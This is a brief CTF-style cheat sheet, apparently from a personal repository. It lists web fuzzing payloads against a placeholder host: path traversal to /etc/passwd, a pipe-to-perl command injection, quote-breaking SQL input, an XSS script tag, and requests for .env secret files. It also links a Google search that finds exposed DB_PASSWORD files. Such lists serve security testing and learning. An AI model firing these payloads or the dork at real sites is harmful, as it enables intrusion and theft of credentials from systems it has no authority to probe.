Fuzzing: https://raw.githubusercontent.com/adeptex/CTF/master/fuzz.txt

```
xxx.com/param[]=a
xxx.com/param=|perl
xxx.com/param=../../../../../../etc/passwd
xxx.com/param='"`#;--
xxx.com/param=<script>alert(1)</script>
xxx.com/.env
xxx.com/page../index.py
```

* [CSRF](https://github.com/adeptex/CTF/blob/master/forum-for-all.md)
* [PHP Laravel .env](https://encrypted.google.com/search?q=DB_PASSWORD+filetype%3Aenv)
* [NGINX file download](xxx.com/page../index.py)
* [Hidden JavaScript Unicode](https://www.stefanjudis.com/blog/hidden-messages-in-javascript-property-names/)